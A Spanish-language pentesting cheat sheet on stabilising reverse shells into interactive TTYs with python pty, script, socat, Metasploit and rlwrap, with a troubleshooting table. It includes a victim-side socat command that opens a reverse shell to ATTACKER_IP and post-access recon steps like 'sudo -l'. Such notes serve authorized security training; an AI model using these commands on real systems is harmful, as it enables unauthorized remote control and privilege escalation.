---
tags: [pentest, reverse-shells, tty, privesc, post-explotacion]
---

# Shell Upgrades - Conseguir una TTY interactiva

Una reverse shell `nc`/`bash` no es interactiva: no hay `Ctrl+C`, `Tab`, flechas, `sudo` ni `su` correctos. Tras conseguir acceso, **estabiliza la shell**. Solo en lab/scope autorizado.

## Paso 0: comprobar qué hay

```sh
tty                  # "not a tty" → hay que upgradear
python3 --version; which python python3 perl script socat stty
echo $TERM           # si está vacío: export TERM=xterm
```

## Método 1: `python3 -c 'import pty; pty.spawn(...)'` (el más usado)

En la víctima:

```sh
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Si falla por glibc/musl:
python3 -c 'import pty,os; os.execv("/bin/sh",["/bin/sh"])'
```

En tu listener (local):

```sh
Ctrl+Z                                  # suspender nc
stty raw -echo; fg                      # terminal raw, reanudar
export TERM=xterm
stty rows 40 cols 120                   # opcional, ajusta a tu terminal
reset
```

Para volver a tu terminal normal al terminar: `Ctrl+Z` → `stty sane` → `fg` (o cerrar la conexión).

## Método 2: `script` (cuando no hay Python)

```sh
script -qc /bin/bash /dev/null
# o:
script /dev/null -c bash
# Luego en el listener local: Ctrl+Z; stty raw -echo; fg; reset; export TERM=xterm
```

## Método 3: `socat` directo (mejor si está instalado)

```sh
# Listener:
socat -d -d TCP-LISTEN:4444,reuseaddr,fork FILE:$(tty),raw,echo=0
# o más simple:
socat -d -d TCP-LISTEN:4444,reuseaddr,fork -
# Víctima:
socat TCP:ATTACKER_IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```
No necesita upgrade posterior: ya es una PTY con `setsid`, `sigint` y `sane`.

## Método 4: Metasploit `shell_to_meterpreter` / `post/multi/manage/shell_to_meterpreter`

```msf
use post/multi/manage/shell_to_meterpreter
set SESSION <id>
run
# Luego: sessions -i <new_id> → shell → para meterpreter
```
O dentro de un `meterpreter`:
```text
shell
```

## Método 5: `stty` + `rlwrap` en el listener (sin PTY remota)

```sh
# Listener local:
rlwrap -Arac nc -lvnp 4444
# Da historial y edición, pero NO convierte en TTY: sudo/su seguirán fallando
```

## Solución de problemas

| Síntoma | Causa / arreglo |
|---|---|
| `sudo` dice *"a terminal is required to read the password"* | No hay TTY → Método 1 o 2 |
| `su` pide pass y no muestra eco, se cuelga | Falta PTY, no escribas la clave aún |
| `Ctrl+C` mata la reverse shell | Sin `setsid`/PTY → usar socat o upgrade |
| No se ven comandos que escribes | `stty raw -echo` aplicado en el lado equivocado; `stty sane` en local |
| `TERM` vacío, salida rarera | `export TERM=xterm` y `reset` |
| `python3: Error: no module named pty` | Binario estático/minimal → probar `script` o `socat` |
| Terminal local queda rota tras salir | `stty sane; reset` en tu terminal local |

## Después del upgrade: rutina inicial

```sh
id; whoami; hostname; uname -a
export TERM=xterm
stty rows 40 cols 120
# Ahora sí: sudo -l, su USER, ssh, vim, less...
```

Ver [[05-REVERSE-SHELLS/Reverse Shells|Reverse Shells]], [[05-REVERSE-SHELLS/Listeners y Payloads|Listeners y Payloads]] y [[07-PRIVESC-LINUX/Linux Privilege Escalation Checklist|PrivEsc Linux]].
